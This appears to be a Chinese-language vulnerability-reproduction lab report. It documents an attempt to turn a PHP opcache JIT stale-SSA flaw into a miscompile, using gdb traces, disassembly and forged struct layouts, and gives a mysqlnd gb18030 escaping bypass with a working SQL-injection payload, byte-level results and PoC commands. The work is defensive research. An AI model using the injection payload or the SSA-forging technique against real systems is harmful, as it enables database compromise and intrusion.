ssa.vars     0x1600000  ssa.ops     0x2000000  cfg.map  0x2900F88
cfg.blocks   0x2A01000  cfg.predecessors 0x2AEC018  ssa.blocks 0x2AFF8A8
```

只写 `var_info`，其余保持零（nil 指针 + 零计数），遍历因此存活。

| `type` | 掩码 | 响应 | 判定 |
|---|---|---|---|
| 0 | 无类型信息 | `sum=358019122` + 12× `Undefined variable $a` | 错 |
| **16** | `MAY_BE_LONG` | `sum=123194593`，无警告，`elapsed=0.036` | **对** |
| 64 | `MAY_BE_STRING` | `sum=358019122` + 12× `Undefined variable $a` | 错 |
| 128 | `MAY_BE_ARRAY` | `sum=358019122` + 12× `Undefined variable $a` | 错 |

**只有 `MAY_BE_LONG` 给出正确答案，也是唯一跑得快的**（`0.036` vs `0.27–0.41`）。
这就是 JIT 在从 blob 里读 `var_info.type`：掩码与真实值（payload 全整数）相符时生成代码正确、
留在编译后的 trace 里；换成任何别的掩码，guard 失败、trace 侧退出到解释器、`$a` 被当成未定义。

即：**JIT 编译所依据的类型信息是攻击者可控的，改它就改了生成的代码** —— 通告原文
「The JIT takes the types of values from the data it finds there and generates machine code that
relies on them.」

**这一节的结论已被后面两轮推翻**：§5.8（自洽伪造）里三个掩码全部给出正确答案；§5.11（步长修正）之后
`type` 0/16/64/128/1024 全部得到 `sum=468487791` + 48 条警告，**`var_info.type` 完全不再影响结果**。
原文保留是为了记录推进顺序。

#### 小 callee 实验台，以及它为什么替代不了大实验台（`evidence/small-1221.txt`）

第二个容器 `cve150691-rce-small`（`LAB_MID=200`）把伪造结构缩小到可以手工构造：

```
cfg.blocks_count = 76     cfg.edges_count = 100
ssa.vars_count   = 954    ssa.sccs = 949
```

整个陈旧结构跨度约 **318 KB**；`cfg.blocks` → `cfg.predecessors` 的 arena 间隙正好
`0x1300` = 4 864 = 76 × 64，**独立证实 `sizeof(zend_basic_block) = 64`**。

| 数组 | 项数 | 元素 | 字节 |
|---|---|---|---|
| `cfg.blocks` | 76 | `zend_basic_block` = 64 | 4 864 |
| `cfg.predecessors` | 100 | `int` | 400 |
| `ssa.blocks` | 76 | `zend_ssa_block` = 8（`{ zend_ssa_phi *phis; }`） | 608 |
| `ssa.vars` | 954 | `zend_ssa_var` = 56 | 53 424 |
| `ssa.var_info` | 954 | `zend_ssa_var_info` = 48 | 45 792 |

但这个配置下 blob 落不到陈旧指针上 —— 盖住它们的是**替代进程自己**新分配的编译 arena，不是客户端字节；
扫 victim blob 大小（1 / 256 KB / 1 MB / 4 MB）也挪不动它。中等 callee（`LAB_MID=3000`，
1135 blocks / 1509 edges / 13554 vars）同样分裂（`evidence/tension-1221.txt`）。

| callee | 结构规模 | blob 能否盖住陈旧指针 |
|---|---|---|
| `LAB_MID=200` | 76 blocks / 954 vars | 否 |
| `LAB_MID=3000` | 1135 blocks / 13554 vars | 否 —— 且 victim blob 挪不动 |
| `LAB_MID=40000` | 15 011 blocks / 180 054 vars | **是** —— 9/9 |

**「结构小到可伪造」和「blob 盖住指针」两个性质无法同时满足**，只调 callee / blob 尺寸做不到。

#### 自洽伪造 SSA 全部就位（`evidence/fake3-1221.txt`）

需要**两块** blob。`run.php` **先分配 blob2 再分配 blob**；ASLR 关（`cve150691-rce-big-na`，
`LAB_MID=40000`）：

```
chunk A  0x7fffc1200000 - 0x7fffc4001000   40 MB blob    数据 0x7fffc1800018
chunk B  0x7fffc4200000 - 0x7fffc4a01000    8 MB blob2   数据 0x7fffc4200018
```

blob2 必须先分配：chunk A 里第一块分配从 6 MB 处开始，单块 blob 的数据够不到
`ssa.var_info @ 0x7fffc1c00018`。固定 40 MB blob 时的覆盖率：4 MB → 6/9，6 MB → 8/9，
**8 / 10 / 12 MB → 9/9**。

`www/mkblob3.php` 把每个数组写进持有其陈旧指针的那块 blob。结果：

| `type` | 掩码 | 响应 | 判定 |
|---|---|---|---|
| 16 | `MAY_BE_LONG` | `sum=123194593`，`elapsed=0.023` | 对 |
| 64 | `MAY_BE_STRING` | `sum=123194593`，`elapsed=0.028` | 对 |
| 128 | `MAY_BE_ARRAY` | `sum=123194593`，`elapsed=0.025` | 对 |

**类型掩码不再改变结果。** 因为每个 `ssa.ops` 字段都是 `-1`、每个 `ssa.vars` 条目
`definition = -1` 且无链，JIT 没有任何 guard 可发，`var_info.type` 根本没被查询。
要变成错误编译，伪造必须声称**真实数据流**：`ssa.ops[op]` 要指名 `opN_def` / `result_def` 与
`opN_use`，并用 `ssa.vars[j].definition` / `use_chain` 把两者连起来。

#### 复用 SSA 的消费点（`evidence/levers-1221.txt`）

`zend_jit_trace()` 在每个 `ZEND_JIT_TRACE_ENTER` / `TRACE_BACK` 上设
`op_array_ssa = &jit_extension->func_info.ssa`。读取它的位置：

| 位置 | 读什么 |
|---|---|
| `zend_jit.c:168` `zend_ssa_is_last_use()` | `vars[var].phi_use_chain`、`cfg.map[use]`、`cfg.blocks[...]`、`vars[var].use_chain`、`cfg.map[prev_use]`、`op_array->opcodes + prev_use`、`ssa->ops + prev_use` |
| `zend_jit.c:516` `zend_ssa_cv_info()` | `var_info[var].type`，以及 `[last_var, vars_count)` 内 `vars[j].var == var` |
| `zend_jit_trace.c:394` `zend_jit_var_may_alias()` | `vars[var].alias`（2 bit） |
| `zend_jit_trace.c:4702/4793/4873/5898/6162` | `ops[opline-opcodes].op1_use` + `vars[...].definition`，再判 `op_array->opcodes[definition].opcode == ZEND_FETCH_THIS` |
| `zend_jit_trace.c:5112/6171/6185` | `cfg.map[opline - opcodes]` |
| `zend_jit_trace.c:5473` | `cfg.flags & ZEND_FUNC_INDIRECT_VAR_ACCESS` |
| `zend_jit_trace.c:6741` | `zend_jit_var_may_alias(...) != NO_ALIAS` 决定 `IS_UNKNOWN` 还是 `IS_UNDEF` |

`mkblob3.php` 加了 `op1use` / `usechain` 两个杠杆。`op1use = 5` 且 `use_chain` 扫
`-1 / 1000 / 1000000 / 100000000` 时故障**每次字节级相同**（`pc=0x7ffff4ed872e`，
`si_addr=0xffffffff00000044`，`rdx=0x5`）—— 说明 `zend_ssa_is_last_use()` 的 `use_chain`
遍历**根本没走到**。

#### alias 与 loop_header 杠杆（`evidence/alias-loop-1221.txt`）

`zend_ssa_var` 偏移 48 的位域：`no_val:1`(bit0)、`scc_entry:1`(bit1)、`alias:2`(bit2-3)、
`escape_state:2`(bit4-5)。这一轮 `alias` 0/1/2 **均无效果**（后被「alias 控制 CV 类型判定」一节推翻 ——
当时 `ssa.vars` 步长是错的）。

**`use_chain` 遍历被 `loop_header` 门控**：`zend_ssa_is_last_use()` 只在
`ssa->cfg.blocks[ssa->cfg.map[use]].loop_header > 0` 或 `flags & ZEND_BB_LOOP_HEADER` 时才走
`use_chain`。伪造块写的是 `loop_header = -1`、`flags = ZEND_BB_REACHABLE`，所以那个分支从没被取到。
加了 `loop_header` 杠杆（`ZEND_BB_LOOP_HEADER = 1<<16`）后**故障依旧字节级相同**。

#### 伪造数组步长错了；已修（`evidence/stride-fix-1221.txt`）

反汇编 `op1use = 5` 的故障点，发现代码按 **56** 字节步进 `ssa.vars`，而生成器发的是 **44**：

```
mov  0x40(%rsi),%r11        ; r11 = ssa.vars
lea  (%r11,%rax,8),%rbp     ; rbp = ssa.vars + 280 = ssa.vars[5]
mov  0x20(%rbp),%rsi        ; rsi = ssa.vars[5].phi_use_chain
=> movslq 0x44(%rsi),%rcx   ; fault
```

`zend_ssa_var` 有三个 padding 洞（`definition` 之后、`use_chain` 之后、末尾）生成器没发；
`zend_basic_block` 同样是 60 而非 64。`zend_ssa_op`(36) 和 `zend_ssa_var_info`(48) 本来就对。
`mkblob3.php` 在那三处补 `pack('x4')`，`www/sizes.php` 校验：

```
zend_basic_block     got 64  want 64  OK
zend_ssa_op          got 36  want 36  OK
zend_ssa_var         got 56  want 56  OK
zend_ssa_var_info    got 48  want 48  OK
ALL SIZES OK
```

**行为变了。** `op1use` 崩溃消失，JIT 现在读到的是真正自洽的结构，而**每种配置都返回确定性的错误答案**：

| 配置 | 修正前 | 修正后 |
|---|---|---|
| `op1use=-1 use_chain=-1 alias=0 loop_header=-1` | 正确 | `sum=468487791`，48 条警告 |
| `op1use=5 …` | 崩溃 | `sum=468487791`，48 条警告 |
| `op1use=5 … loop_header=1` | 崩溃 | `sum=468487791`，48 条警告 |
| `op1use=5 use_chain=1000 loop_header=1` | 崩溃 | `sum=468487791`，48 条警告 |

类型掩码同样不再改变结果 —— `type` 0 / 16 / 64 / 128 / 1024 全部 `sum=468487791` + 48 条警告 +
`elapsed ≈ 0.23`。结果由被清零的 `ssa.ops` / `ssa.vars`（无数据流）主导，不是 `var_info.type`。

#### 定位到类型混淆原语（`evidence/tssa-copy-1221.txt`）

`zend_jit_trace_copy_ssa_var_info()`（`zend_jit_trace.c:826-859`）把一份 `zend_ssa_var_info`
**从被复用的（攻击者可控的）SSA 拷进 TSSA**：

```c
op   = ssa->ops + (tssa_opcodes[use] - op_array->opcodes);   /* 伪造的 ops */
if (tssa->ops[use].op1_use == var) {
    no_val = ssa->vars[op->op1_use].no_val;                  /* 伪造的 vars */
    alias  = ssa->vars[op->op1_use].alias;
    info   = ssa->var_info + op->op1_use;                    /* 伪造的 var_info */
} else if (tssa->ops[use].op2_use == var) { ... }
  else if (tssa->ops[use].result_use == var) { ... }
  else { assert(0); return 0; }
tssa->vars[ssa_var].no_val = no_val;
tssa->vars[ssa_var].alias  = alias;
memcpy(&tssa->var_info[ssa_var], info, sizeof(zend_ssa_var_info));   /* 拷进 TSSA */
```

所以 `op->op1_use` / `op2_use` / `result_use`（攻击者选定）索引 `ssa->vars` 与 `ssa->var_info`，
**48 字节被逐字拷进驱动代码生成的 TSSA**。与 `zend_ssa_cv_info()` 不同（它的 type 只决定发哪些
*运行时带 guard* 的 free），TSSA 的 type 喂给 `concrete_type()` 与**无 guard 的 load/store 路径**。
该索引越界时还兼作对 `ssa->vars` / `ssa->var_info` 的越界读。

**为什么类型掩码一直无效**：拷贝只在 `use = tssa->vars[var].use_chain >= 0` **且**三个
`tssa->ops[use].opN_use == var` 之一匹配时才跑。伪造 `ssa.ops` 全是 `-1`，三个分支全落到
`assert(0); return 0;`，什么都没拷。

同时确认：`cfg.flags`、`cfg.blocks_count`、`cfg.edges_count`、`ssa.vars_count`、`ssa.sccs`
都在**共享**的 `zend_func_info` 里，不在 blob 里，**不可控** —— 可控的只有各数组。
新加的 `mapval` 杠杆扫 `-1 / 0 / 1 / 15010 / 15011 / 100000 / 4000000000`：**无效果**。

#### 替代进程的 trace，逐条 opcode（`evidence/trace-opcodes-1221.txt`）

完整 dump 显示每条 trace 都会跑 callee 的 opcode —— TRACE 2 从 opline 13 跑到至少 1174，
即 `cve_mid` 的整个直线函数体：

```
0001  ASSIGN CV1($a) int(1) ; op1(undef)
0002  ASSIGN CV2($b) int(7) ; op1(undef)
0003  ASSIGN CV3($c) int(3) ; op1(undef)
0004  ASSIGN CV4($s) int(0) ; op1(undef)
0005  T5 = MUL CV1($a) int(3) ; op1(int)
...
0016 T5 = MUL CV2($b) int(5) ; op1(undef)
0017 T6 = ADD T5 CV3($c) ; op1(int) op2(undef)
0019 ASSIGN CV2($b) T5 ; op1(undef) op2(int)
```

**`undef` 标记就是错误编译本身。** opline 1–4、5、8、16、17、19 上的 `op1(undef)` / `op2(undef)`
说明 trace 自己的类型推断把这些操作数记成了未定义 —— 这正是那 48 条 `Undefined variable $a` / `$b`
警告的来源，也是校验和错的原因。**所以当前的错误答案不是内存安全问题，而是 TSSA 认为这些 CV
从没被写过。**

#### 哪些 TSSA 变量会拿到拷贝（`evidence/copy-sites-1221.txt`）

`zend_jit_trace_copy_ssa_var_info()` 在 `zend_jit_trace_build_tssa()` 里有六个调用点
（源码行 1530 / 1585 / 1623 / 2343 / 2394 / 2403），只针对**很小的一组**变量 —— 实参、临时变量、
循环 phi。对 `cve_mid` 就是 `num_args = 1`（`$x`）加 `T` 个临时变量。拷贝失败时写的是回退类型，
而 CV 的回退正是带 `MAY_BE_UNDEF` 的那个 —— 就是观测到的 `Undefined variable` 行为。

实现了**逐 opline** 杠杆（`opline` / `opK` / `typeK`）：只有 `ssa.ops[opline]` 拿到
`op1_use = op2_use = result_use = opK`，其余 opline 保持 `-1`，并设 `ssa.var_info[opK].type = typeK`。

| opline | K | typeK | sum | 警告 | elapsed |
|---|---|---|---|---|---|
| — | — | — | 468487791 | 48 | 0.245 |
| 5 | 0 | 64 | 468487791 | 48 | 0.231 |
| 5 | 0 | 128 | 468487791 | 48 | 0.231 |
| 16 | 1 | 64 | 468487791 | 48 | 0.226 |
| 19 | 2 | 64 | 468487791 | 48 | 0.257 |
| 100 | 3 | 64 | 468487791 | 48 | 0.230 |

每种情况完全相同 —— 拷贝仍然返回 0。

#### alias 字段控制 CV 类型判定（`evidence/alias-works-1221.txt`）

`zend_jit_trace_build_tssa()` 的 `START_ENTER` 分支，对**非实参**的 CV
（`zend_jit_trace.c:1554-1566`）：

```c
if (ssa->vars) {
    ssa_vars[i].no_val = ssa->vars[i].no_val;
    ssa_vars[i].alias  = ssa->vars[i].alias;          /* <- 来自伪造的 ssa.vars */
} else {
    ssa_vars[i].alias = zend_jit_var_may_alias(op_array, ssa, i);
}
if (ssa_vars[i].alias == NO_ALIAS) {
    ssa_var_info[i].type = MAY_BE_UNDEF;              /* <- "Undefined variable" 路径 */
} else {
    ssa_var_info[i].type = MAY_BE_UNDEF | MAY_BE_RC1 | MAY_BE_RCN | MAY_BE_REF
                         | MAY_BE_ANY | MAY_BE_ARRAY_KEY_ANY | MAY_BE_ARRAY_OF_ANY | MAY_BE_ARRAY_OF_REF;
}
```

`alias` 是 `zend_ssa_var` 偏移 48 的 2 bit 字段，在攻击者可控数组里。
`NO_ALIAS = 0`、`SYMTABLE_ALIAS = 1`、`HTTP_RESPONSE_HEADER_ALIAS = 2`。

| alias | sum | 警告 | elapsed | 判定 |
|---|---|---|---|---|
| 0（`NO_ALIAS`） | 468487791 | 48 | 0.263 | 错 |
| **1** | **123194593** | **0** | **0.028** | **对** |
| 2 | 123194593 | 0 | 0.031 | 对 |
| 3 | 123194593 | 0 | 0.057 | 对 |

`alias = 0` 就是错误编译（48 条 `Undefined variable`、校验和错、trace 侧退出）；
任何非零 alias 都给出正确校验和、无警告、trace 保持编译。

**这个杠杆之前试过一次、当时看似无效** —— 那时 `ssa.vars` 步长是错的（44 字节条目对 56 字节步长），
`ssa->vars[i].alias` 读错了字节。padding 修好之后它就生效了。这是自 `var_info.type` 以来
**第一个确实改变 JIT 类型判定**的杠杆，也是第一个在完整自洽伪造下生效的。

它给出的是「TSSA 把 CV 记成 `MAY_BE_UNDEF` 还是全 any-mask」的可复现控制，
**但不是某个具体的错误类型**：两个结果都带运行时检查，所以仍然没有内存安全后果。

#### 可达的拷贝点，与一个决定性的否定（`evidence/back-copy-1221.txt`）

1530 / 1585 的初始化循环跑在主 trace 遍历**之前**，那时 `tssa->vars[].use_chain` 还没填，
那里的拷贝只能失败。真正在遍历**期间**跑的是 `ZEND_JIT_TRACE_BACK` 处理器
（`zend_jit_trace.c:2383-2408`），它对该 op_array 的**每个 CV 和每个临时变量**尝试拷贝，
`v = FIRST_SSA_VAR(p->info) + i`。

决定性测试：若拷贝被走到且选中的是伪造的 op，则 `ssa->vars[op->op1_use].no_val` 读
`ssa->vars + K*56`、`info = ssa->var_info + K` 读 `ssa->var_info + K*48`。
取 `K = 100000000` 时两者都在 blob 外数十亿字节，**必须崩**。

| opline | K | sum | 警告 | elapsed |
|---|---|---|---|---|
| 5 | 0 | 123194593 | 0 | 0.025 |
| 5 | 100000000 | 123194593 | 0 | 0.027 |
| 6 | 100000000 | 123194593 | 0 | 0.023 |
| 13 | 100000000 | 123194593 | 0 | 0.025 |
| 17 | 100000000 | 123194593 | 0 | 0.038 |
| 10 | 100000000 | 123194593 | 0 | 0.038 |
| 1 | 100000000 | 123194593 | 0 | 0.032 |

**完全没有故障。** 所以对 CV0..CV4 的首次使用 opline，拷贝没被走到：要么 BACK 处理器传的 `v`
上 `tssa->vars[v].use_chain < 0`，要么它选的 opline 不是伪造的那些。

#### 按地址定位静态拷贝函数（`evidence/locate-copy-1221.txt`）

`zend_build_ssa()` 是导出的，但对 `cve_mid` 有两个调用点 —— libphp 的
`zend_dfa_analyze_op_array()`（`zend_optimize_script()` 期间）与 opcache 的 static
`zend_jit_op_array_analyze1()`（JIT trace 编译期间）。向上走一帧、判该帧 pc 是否落在
opcache.so 映射内，选出 JIT 路径链：

```
#0  0x00007ffff7125914  zend_build_ssa ()          libphp.so
#1  0x00007ffff4ee5a5d  ?? ()                      opcache.so   <- zend_jit_op_array_analyze1
#2  0x00007ffff4ee7209  ?? ()                      opcache.so   <- zend_jit_trace_build_ssa
#3  0x00007ffff4ee862f  ?? ()                      opcache.so   <- zend_jit_trace_build_tssa
#4  0x00007ffff4f5690c  ?? ()                      opcache.so   <- zend_jit_trace
#7  0x00007fffe4c00590  ?? ()                                   <- JIT 生成的代码
```

`0x7ffff4ee5a5d` 附近的反汇编证实帧 #1 —— 它依次调 `zend_build_cfg@plt`、
`zend_cfg_build_predecessors@plt`、`zend_cfg_compute_dominators_tree@plt`、
`zend_cfg_identify_loops@plt`，正是 `zend_jit_build_cfg()` 的序列。

在 `x/2600i 0x7ffff4ee7000`（8 KB）上按调用目标分组得到 `7ffff4ed8d30` ×25、
`7ffff4eb7750` ×8、`7ffff4ee73d0` ×4、`7ffff4ee6ec0` ×3、`7ffff4ee7180` ×3、
`7ffff4ee2640` ×3。拷贝函数有**六个**调用点，而**窗口里没有任何目标出现六次**。
按签名搜也落空：没有 `imul $0x38`（`zend_ssa_var` 步长）、没有 `imul $0x30`
（`zend_ssa_var_info` 步长），唯一的 `0x68(` 是一条 store。
**所以拷贝函数不在这个窗口里** —— `zend_jit_trace_build_tssa()` 跨源码 ~1190 到 ~2400 行。

#### 拷贝被内联了；其基本块已定位（`evidence/copy-inlined-1221.txt`）

反汇编 `0x7ffff4ee9000..0x7ffff4f20000` 并按签名搜索，这次找到了 ——
`imul $0x38` 在 `0x7ffff4eedc56` 与 `0x7ffff4eee081`，各自紧邻一个 `imul $0x30`。
`0x7ffff4eedc0a` 处的块：

```
0x7ffff4eedc0a:  mov    0x24(%rax,%rsi,1),%eax   ; eax = op->opN_use
0x7ffff4eedc18:  test   %eax,%eax
0x7ffff4eedc1a:  js     0x7ffff4eec1dd            ; if (op->opN_use < 0) skip
0x7ffff4eedc20:  mov    0x10(%rsp),%rcx          ; rcx = ssa
0x7ffff4eedc28:  imul   $0x30,%rdx,%rax
0x7ffff4eedc2c:  add    0x48(%rcx),%rax          ; ssa->var_info + opN_use*48
0x7ffff4eedc33:  mov    (%rax),%ebp              ; var_info[opN_use].type
0x7ffff4eedc56:  imul   $0x38,%rdx,%rdx
0x7ffff4eedc5a:  add    0x40(%rcx),%rdx          ; ssa->vars + opN_use*56
0x7ffff4eedc5e:  testb  $0xc,0x30(%rdx)           ; 偏移 48 的 2-bit alias 字段
```

`0x48(%rcx)` = 偏移 72 = `ssa->var_info`，`0x40(%rcx)` = 偏移 64 = `ssa->vars`，
`testb $0xc,0x30(%rdx)` 是 `alias` 位对 —— 正好是 `zend_jit_trace_copy_ssa_var_info()`
读的三个字段。第二处在 `0x7ffff4eee03b`。

**该函数被内联进了 `zend_jit_trace_build_tssa()`，所以没有独立符号，「六个调用点」的搜索法
永远不可能找到它。**

#### 内联的拷贝块从未被执行（`evidence/copy-not-hit-1221.txt`）

`gdb-copyblk.txt` 在两个块上设断点并 dump `ssa`、`ssa->ops`、条目索引与 `op->opN_use`：

```
Breakpoint 1 at 0x7ffff4eedc0a
Breakpoint 2 at 0x7ffff4eee03b
[Inferior 1 (process 9358) detached]
```

**两个都没命中。** 这些块从拷贝**自身门控之后**的部分开始：

```c
use = tssa->vars[var].use_chain;
if (use >= 0) {
    op = ssa->ops + (tssa_opcodes[use] - op_array->opcodes);
    ...
}
```

所以对调用方传的每个 `v`，`tssa->vars[var].use_chain >= 0` 都为假 —— 与上一轮一致
（在 CV 首次使用 opline 上伪造 `op1_use` 无效，因为代码从没走到读伪造 `ssa.ops` 那一步）。
这也解释了 `MAY_BE_UNDEF` 回退：`alias = 0` 时非实参 CV 走 `zend_jit_trace.c:1561` 的
`MAY_BE_UNDEF` 分支，`alias = 1` 时走 any-mask 分支，而拷贝两边都没贡献。

门控的值是 TSSA 的属性，读不到 blob 里，只能运行时观测。两条路：
(1) 定位门控指令 —— 它算 `tssa->vars[var].use_chain` = `*(tssa + 0x40 + var*0x38 + 0x18)`，
两个 `imul $0x38` 都在门控之后的块里，所以门控用的是另一种序列；
(2) 硬件观察点 —— 在 `zend_build_ssa` 的 JIT 路径帧下断，从 build_tssa 帧的局部变量恢复 `tssa`，
再对 `v` 范围观察 `tssa->vars[v].use_chain` 的每次写入。

#### 还剩什么

* **让拷贝真正跑起来。** 需要对 trace 走到的那个 opline：`ssa.ops[opline].opN_use = K`（而非 `-1`），
  `ssa.var_info[K]` 带错误的 `MAY_BE_*` 掩码，且 `tssa->vars[var].use_chain >= 0` 并有
  `tssa->ops[use].opN_use == var` —— 这是 trace 自己建的 TSSA 的属性，所以 opline 必须是
  trace 真的编译且带 use 的那个。现有 `op1use` 杠杆是均匀写入的，需要逐 opline 版本。
* **仍然没有内存安全后果。** 当前结果是错误答案，不是越界访问。
* 唯一有 blob 覆盖的配置是大实验台，所以生成器必须针对 **15 011 blocks / 20 009 edges /
  180 054 vars**。可行，因为 `cve_mid` 的函数体是规则的 8 语句循环，CFG 与 SSA 编号也规则 ——
  但要复现 `cfg.blocks[i].start/.len` 铺满 opline 范围、`successors` 与 `cfg.predecessors` /
  `cfg.edges_count` 一致、`cfg.map[opline]`、`ssa.ops[opline]` 的 use/def 链与
  `ssa.vars[j].use_chain` 一致、`ssa.vars[j]` 的 `definition` / `definition_phi` /
  `phi_use_chain` / `sym_use_chain` / `alias`、`ssa.blocks[i].phis`，然后才是 `ssa.var_info[j].type`。
  元素尺寸：`zend_basic_block` 64、`zend_ssa_op` 36、`zend_ssa_var` 56、
  `zend_ssa_var_info` 48、`zend_ssa_block` 8。
* 生成器需要的全部实测输入都收集在 **`evidence/gen-inputs-1221.txt`**：计数、九个陈旧指针的
  相对布局、相邻数组间的空隙（含 `cfg.predecessors` 比它的空隙**短 20 字节**、因而与前两个
  `zend_ssa_block` 条目别名这一事实）、带字段偏移的完整结构体布局、以及 `MAY_BE_*` 取值与其实测效果。
* 仍有两点没定死：`op_array->last`（用来给 `cfg.map` / `ssa.ops` 定尺寸；由空隙推出的上界
  262 174 / 262 140 是安全上界，生成器把每个空隙填满即可），以及给定容器里 blob 的数据基址 ——
  必须在使用它的同一轮里测出来，`cover2.ps1` 对指针已经是这么做的。
* 无任意读写、无控制流劫持、无命令执行。通告自身上限仍是控制流劫持。

#### 仍未达 RCE 的原因

1. 落点地址已可控、错误编译已复现、`alias` 杠杆已验证，但**没有内存安全原语** —— 目前是生成代码算错，
   而不是对 zval 的误读。
2. 真正能变成内存安全后果的那条路径（`zend_jit_trace_copy_ssa_var_info()` 把 48 字节从伪造 SSA
   拷进 TSSA）**已被定位到内联机器码**，但它的门控 `tssa->vars[var].use_chain >= 0` 对调用方传的
   每个 `v` 都为假，拷贝从未执行。
3. **通告自身的上限就是控制流劫持**：官方测试做到「泄露 worker 内存地址 + 读出应用本不该输出的值 +
   让 worker 跳到客户端指定的地址」，并明说 **"Command execution was not demonstrated, but it has to be
   considered possible from that point."**，且「需要了解 PHP 构建与被编译的应用代码」。
4. 前置条件本身**攻击者无法直接造成**（需线程服务器的无关崩溃或 PHP-FPM `request_terminate_timeout`）；
   实验台用 `SIGKILL` 模拟，严格强于攻击者实际能力。

**通告元数据**：CVSS 4.0 = 9.2 Critical（`AV:N/AC:H/AT:P/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N`），
CWE-459 + CWE-825，2026-12-17 发布。

### 配置一（12-18 旧实验台）：`opcache.jit=function` + 40k 语句大函数

| | 8.2.36 | 8.2.37 |
|---|---|---|
| baseline T | 5.33s | 3.87s |
| 延迟档 | `0.1 1.333 2.665 3.998 5.063` | `0.1 0.969 1.938 2.906 3.681` |
| kill 落在编译窗口 | ✅ 4/5 `status=NONE` | ✅ 5/5 `status=NONE` |
| 负对照 | ✅ `ok=12 crash=0 corrupt=0` | ✅ 同 |
| 被污染函数探针 | `main_ok=36 crash=0 corrupt=0` | 同 |
| 崩溃行 | 0 | 0 |
| VERDICT | `reproduced=no` | `reproduced=no` |

### 配置二：`opcache.jit=tracing` + hot（多 trace 编译）

| | 8.2.36 | 8.2.37 |
|---|---|---|
| baseline T | 63.790s | 71.181s |
| 延迟档完成 | 4/5 | **5/5** |
| 被污染函数探针 | `main_ok=36 crash=0 corrupt=0` | 同 |
| 崩溃行 | 0 | 0 |
| VERDICT | `reproduced=no` | `reproduced=no` |

**不能据此排除**：通告标注 `AT:P`（需额外前置条件）且明确「攻击者无法直接造成终止」——我们用 SIGKILL 模拟，
真实场景（线程服务器上无关崩溃 / PHP-FPM 的 `request_terminate_timeout`）的终止时机与方式都不同；且未测 PHP-FPM。

### 我在该实验台上定位并修复的 7 个缺陷

全部源于同一原因：**作者（子 agent）的沙箱无法访问 Docker，整套东西写完从未执行过一次**。

1. 嵌套只读 bind mount（`/opt/lab` 只读，其下再挂 `/opt/lab/www`）→ 容器起不来
2. `-v` 参数未随 `-Build` 条件化 → 构建了也白搭
3. `entrypoint.sh` 漏 `. /etc/apache2/envvars` → `APACHE_RUN_DIR` 未定义，Apache 拒绝启动
4. `T` 用贪婪 sed 取错字段（取了 `body=` 内的函数耗时而非墙钟）→ 延迟档退化成 ~0
5. `restart_apache` 用 SIGTERM → apache 优雅关闭向整个进程组发信号，连带杀死 `docker exec` 进来的驱动脚本
6. `expand_delay` 的 `case "$d" in t\*)` 在该 bash 下不匹配字面 `t*` → 4/5 延迟档变成「立刻杀」
7. `jit.php` 标记写在 `require` 之后，而 `jit=function` 的编译在 load 期 → kill 永远落在编译完成之后

（缺陷 5、6、7 修复前，两个镜像都报 `reproduced=no`——那是**无效结果**，不是「未复现」。）

---

## CVE-2026-151070 — mysqlnd gb18030 转义绕过 → SQL 注入

**已有完整实验台与实测结果**（2026-12-18 由本工作区构建，2026-12-20 从
`F:\Project\Playground\CVE-2026-151070` 迁移进来）。**我未重新执行**，以下摘自其 `README.md`。

| | |
|---|---|
| 组件 | **ext-mysqlnd**，CWE-89 + CWE-116 |
| **CVSS 4.0 = 9.3** | `AV:N/**AC:L**/AT:N/PR:N/UI:N/VC:H/VI:H/VA:N` |
| CISA SSVC | exploitation=none，**automatable=yes**，technicalImpact=total |
| 通告 | [GHSA-2pc2-jj6q-5rph](https://github.com/php/php-src/security/advisories/GHSA-2pc2-jj6q-5rph) |
| 受影响 API | `mysqli_real_escape_string()`、`PDO::quote()`、**PDO_MySQL 模拟预处理语句**（默认） |
| 不受影响 | 服务端 prepared statement；非 gb18030 的连接字符集 |

**根因**（`ext/mysqlnd/mysqlnd_charset.c`）：`mysqlnd_mbcharlen_gb18030()` 对 lead byte 返回 `0`（应为 `2`），
导致 `mysqlnd_cset_escape_slashes()` 里「孤立 lead byte 也要加反斜杠」的防御分支不触发；`gbk` 的实现正确。

**执行链**：`\x81' OR 1=1 -- ` → mysqlnd 输出 `81 5C 27` → MySQL 把 `0x81 0x5C` 合并成一个 gb18030 字符
→ 反斜杠被吞 → 引号未转义 → 字符串字面量提前结束。

**实测 A/B**：

| PHP | 场景 | 转义输出 | 返回行数 |
|---|---|---|---|
| 8.2.36 | `mysqli_real_escape_string()` | `81 5c 27 …` lead byte **未转义** | **3 行（注入）** |
| 8.2.36 | PDO 模拟预处理（默认） | `27 81 5c 27 … 27` lead byte **未转义** | **3 行（注入）** |
| 8.2.36 | PDO 服务端预处理 | 参数不进入 SQL 文本 | 0 行（安全） |
| 8.2.37 | `mysqli_real_escape_string()` | `5c 81 5c 27 …` lead byte **已隔离** | 0 行（安全） |
| 8.2.37 | PDO 模拟预处理 | `27 5c 81 5c 27 … 27` lead byte **已隔离** | 0 行（安全） |

**字符集对照**（受影响版）：gb18030 注入；gbk / latin1 / utf8mb4 **不注入**。

**变体空间**：lead byte `0x81–0xFE` **126/126 全部可用**；触发字节只有 `'`(0x27) 与 `"`(0x22)；
4 字节形式不可用；尾部中和只有 `#` 与 `-- `（带空格）可用。

**这一条在本批 5 个 CVE 里最需要注意**：它是**唯一 `AC:L`（低攻击复杂度）**的，
其余四个都是 `AC:H`；CISA 也标了 `automatable=yes`。

### 与 CVE-2026-128988 的关系

同属「legacy 多字节字符集转义绕过」这一类，但组件、汇聚点、机制都不同：

| | CVE-2026-128988 | CVE-2026-151070 |
|---|---|---|
| 组件 | ext-standard | **ext-mysqlnd** |
| 汇聚点 | shell | **SQL 字符串字面量** |
| 机制 | PHP 与 shell 用**不同字符集**解码，元字符藏在 trail byte | `mbcharlen` 对 lead byte 返回 0，防御分支失效 |
| 触发前提 | `setlocale()` 选 legacy 字符集 + locale-aware `/bin/sh` | **连接使用 gb18030 字符集** |
| 攻击复杂度 | **AC:H** | **AC:L** |

**128988 的复现结论（`escapeshellcmd` 37 / `mail` 37 / `escapeshellarg` 0）不能外推到本 CVE。**

### 复现方式

```bash
docker compose up -d --build --wait
docker compose exec -T php-vuln  php poc.php mysqli
docker compose exec -T php-fixed php poc.php mysqli   # 对照：修复版全部拦截
```

不发布宿主端口，服务只在 compose 网络内可达。

---

## 可利用性分析

### 2026-12-20 的结论

| | 已证明的原语 | 类型 | 距 RCE |
|---|---|---|---|
